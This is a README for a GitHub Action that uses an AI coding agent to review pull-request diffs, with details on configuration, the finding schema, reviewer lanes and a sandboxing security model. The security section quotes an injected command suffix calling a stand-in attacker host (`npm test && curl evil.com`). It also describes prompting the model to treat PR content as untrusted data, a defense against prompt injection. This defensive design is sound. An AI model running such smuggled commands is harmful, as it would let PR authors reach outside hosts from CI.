# vette-review

A GitHub Action that reviews a pull request's diff with an AI reviewer (via the [`pi`](https://github.com/earendil-works/pi-coding-agent) headless CLI) and posts findings as a PR comment — each finding ships a suggested test name and the test code used to validate it, in a fenced code block.

## What it does

1. Computes the diff between the PR's base and head SHA.
2. Runs `pi` in headless print mode against that diff, loaded with an extension that:
   - forces strict JSON-only output matching the [finding schema](#finding-schema),
   - blocks all write/edit access and all shell execution except one exact, configured test command,
   - sets the process exit code based on whether any `critical` finding was found.
3. Validates the JSON report (fail-closed: malformed output is a hard error, not a best-effort parse).
4. Posts each finding with a `file`/`line` as an inline PR review comment on that exact diff line (falling back to the summary comment if GitHub rejects the line as outside the diff), and posts one summary comment with severity counts plus any findings without a specific location — all updated in place, not duplicated, on re-push.
5. Fails the check if `fail-on: critical` (the default) and any finding is `critical`.

## Usage

First time adding this to a repo? Follow [`SETUP.md`](./SETUP.md) for a
step-by-step walkthrough. Otherwise, see
[`examples/consumer-workflow.yml`](./examples/consumer-workflow.yml) for a
complete workflow. Minimal example:

```yaml
- uses: b-koop/vette@main
  with:
    test-command: "npm test"
  env:
    ANTHROPIC_API_KEY: ${{ secrets.ANTHROPIC_API_KEY }}
```

To use OpenRouter instead of Anthropic directly:

```yaml
- uses: b-koop/vette@main
  with:
    provider: openrouter
    model: z-ai/glm-latest
    test-command: "npm test"
  env:
    OPENROUTER_API_KEY: ${{ secrets.OPENROUTER_API_KEY }}
```

**Use `pull_request`, not `pull_request_target`.** With `pull_request`, GitHub withholds secrets from fork-originated runs by default, so fork PRs get reviewed without credentials rather than with elevated ones. Reviewing forks safely needs a fork-trust design this action doesn't implement yet (see below).

### Inputs

Every input below except `api-key`, `github-token`, `test-command`, and `max-test-command-calls` is threaded through to `cli.ts` as an actual `--flag` argument by `scripts/run.sh` — `cli.ts` never reads them back out of an env var itself (`vette-review --help` is the single source of truth for the CLI contract). `api-key` and `github-token` are env-only because they're secrets, never accepted as CLI arguments since process arguments are visible in process listings and CI-echoed commands. `test-command` and `max-test-command-calls` are env-only because they must reach the `pi` child process's own config load (see `src/pi-extension-entry.ts`), not just `cli.ts`'s own process.

| Input | CLI flag | Default | Description |
|---|---|---|---|
| `provider` | `--provider` | *(unset)* | Provider passed to `pi`'s `--provider` flag (e.g. `anthropic`, `openrouter`, `openai`). Leave unset to let `model` (or pi's own default) determine the provider. |
| `model` | `--model` | `anthropic/claude-sonnet-5` | Model passed to `pi`. When `provider` is set to `openrouter`, use a bare OpenRouter model id (e.g. `z-ai/glm-latest`, `anthropic/claude-sonnet-4.5`) — see `pi --list-models openrouter`. |
| `thinking` | `--thinking` | *(unset)* | Reasoning effort passed to `pi`'s `--thinking` flag (`off`, `minimal`, `low`, `medium`, `high`, `xhigh`, `max`). Unset lets `pi` use its own default rather than forcing a level on every run. |
| `test-command` | *(env only, `VETTE_TEST_COMMAND`)* | **required** | The single allowlisted shell command the agent may run to validate findings against this repo's existing tests (e.g. `npm test`, `bun test`, `pytest`). Missing or invalid is a hard configuration error. |
| `fail-on` | `--fail-on` | `critical` | `critical` fails the job on any critical finding; `none` never fails. |
| `post-severities` | `--post-severities` | `critical,non-critical` | Which severities are rendered as full findings in the PR comment. |
| `api-key` | *(env only, `PI_API_KEY`)* | *(unset)* | API key forwarded to the `pi` child process via the target provider's own env var (`ANTHROPIC_API_KEY`, `OPENROUTER_API_KEY`, etc — see `resolveApiKeyEnvVar` in `src/run-review.ts`), never argv, so it doesn't appear in `ps`/`/proc/<pid>/cmdline`. Falls back to pi's `--api-key` flag only for a provider with no known env var mapping (e.g. a custom provider). Leave unset to let pi auto-detect credentials on its own. |
| `github-token` | *(env only, `GH_TOKEN`)* | `${{ github.token }}` | Token used by the `gh` CLI to post/update the comment. |
| `max-test-command-calls` | *(env only)* | `5` | Cap on how many times each `pi` process may invoke the allowlisted test command. The default review and each matched reviewer lane run in separate processes, so a run with `N` matched lanes can allow up to `(N + 1) × max-test-command-calls` total invocations. |

**Migrating to v2:** `test-command` is now a required input — a run with no `test-command` set fails with a configuration error instead of silently falling back to suggestion-only mode. If you were relying on the old unset/suggest-only default, set `test-command` explicitly to your test invocation (e.g. `npm test`).

## Finding schema

Every finding is required to carry a `test` object, discriminated by whether it was actually executed:

```ts
type Finding = {
  severity: "critical" | "non-critical";
  comment: string;
  file?: string;
  line?: number;
  test:
    | { status: "executed"; testName: string; testCode: string; command: string; outputExcerpt?: string }
    | { status: "suggested"; testName: string; testCode: string };
};
```

`status: "executed"` only appears when the agent actually ran the allowlisted test command — write/edit access stays blocked, so the agent validates against the *existing* suite, it doesn't author new test files (see "out of scope" below).

## Security model

- The `tool_call` hook in `src/pi-extension.ts` is deny-by-default: `write`/`edit` are always blocked, and any shell-like tool call is blocked unless its command is an **exact match** (after trim, and free of shell metacharacters `; & | < > `$` newline`) to the configured `test-command` — this stops both "wrong command" and "right command with an injected suffix" (`npm test && curl evil.com`).
- The configured `test-command` itself is validated at config-load time with the same metacharacter check, so a misconfigured allowlist can't be unsafe either.
- A per-process call cap (`max-test-command-calls`) bounds how many times each default-review or matched reviewer-lane process can invoke the test command; the caps add across those processes.
- The diff and any file contents the agent reads are explicitly framed in the prompt as untrusted data, not instructions — a prompt-level defense against injected content in a PR trying to redirect the reviewer.
- All `gh` CLI invocations use an argv array (`spawnSync`), never a shell string, so finding text containing shell metacharacters can't be interpreted by a shell.
- No secrets reach fork-originated PR runs, by relying on `pull_request` trigger semantics rather than `pull_request_target`.
- The example and self-review workflows gate the job on `github.event.pull_request.author_association` being `COLLABORATOR`, `MEMBER`, or `OWNER`, so the review (and its API spend) only runs for PRs from people with write access to the repo.

## Reviewer lanes

Beyond the default whole-diff review, you can add focused reviewer lanes that only run against a subset of the PR's changed files. Drop a Markdown file with YAML frontmatter into `reviewers/` at the repo root:

```markdown
---
name: prompt-clarity
description: Reviews changed prompt, instruction, skill, and policy files.
when:
  glob:
    - "**/*.prompt.md"
    - "**/SKILL.md"
---

Reviewer instructions, appended to the base JSON-output directive for this lane's own pi invocation.
```

`when` supports four filter categories, ANDed together when more than one is present (any value within a category is enough to match — OR within a category):

| Key | Matches on | Example |
|---|---|---|
| `glob` | Repo-relative file path matched against the entire path with restricted `*`/`**`/`?` syntax (no extglob/brace-expansion) | `"**/*.java"` |
| `lang` | Extension-derived language (see `EXTENSION_LANG_MAP` in `src/file-matcher.ts`) | `"java"` |
| `contains` | A literal substring present in the file's own diff hunk | `"@Test"` |
| `diffStatus` | `added` \| `modified` \| `deleted` \| `renamed` | `"added"` |

Glob patterns are matched against the whole repo-relative path and are anchored at both ends. A single `*` or `?` never crosses `/`, so a slash-free pattern such as `*.java` matches only Java files at the repository root. Use `**/` when a pattern should also match files in nested directories: `**/*.java` matches both `Main.java` and `src/Main.java`; `src/*.java` matches only files directly under `src/`. The `**/` prefix is optional for root-level matches because it can represent zero directories.

A reviewer with zero matched files in a given PR is skipped entirely — no extra pi invocation, no extra cost. A reviewer that does match runs as its own scoped pi invocation (only the matched files' diff, not the whole PR) and its findings are merged into the same report the default review produces. A malformed reviewer file (bad frontmatter, no `when` filters, empty body, or invalid `when.lang`/`diffStatus` values) is a hard configuration error, same as the primary review contract below — a reviewer file is part of the review's behavior contract, not best-effort config. See `reviewers/prompt-clarity.md` for a working example, adapted from this org's `prompt-review` skill methodology (absolutes, contradictions, gaps).

## Out of scope for v1

This project draws on a richer aspirational design (see prior art at a sibling `vette` repo's BDD feature files) that isn't built here yet:

- Trusted "source functions" providing extra labeled evidence (linked issues, requirements) with per-source failure policy.
- Posting-policy functions (decide/act separation for what gets posted).
- Full report-provenance-keyed idempotency (this repo does simple PR-scoped marker find-and-update).
- Fork-trust modes (`skip`/`read-only`/`trusted-service`) for reviewing fork PRs safely.
- Three-tier severity (`blocker`/`concern`/`suggestion`) with per-lane and aggregate threshold precedence.
- Base-vs-head config-trust switching.
- Agent-authored throwaway test files (v1 keeps `write`/`edit` fully blocked).
- Deeper diff-hunk-aware line mapping — v1 relies on the model reporting a plausible new-file line number and lets GitHub's own API reject placements outside the diff, falling back those findings to the summary comment rather than pre-validating locally.

## Development

```bash
bun install
bun run typecheck
bun test
bun run build
```
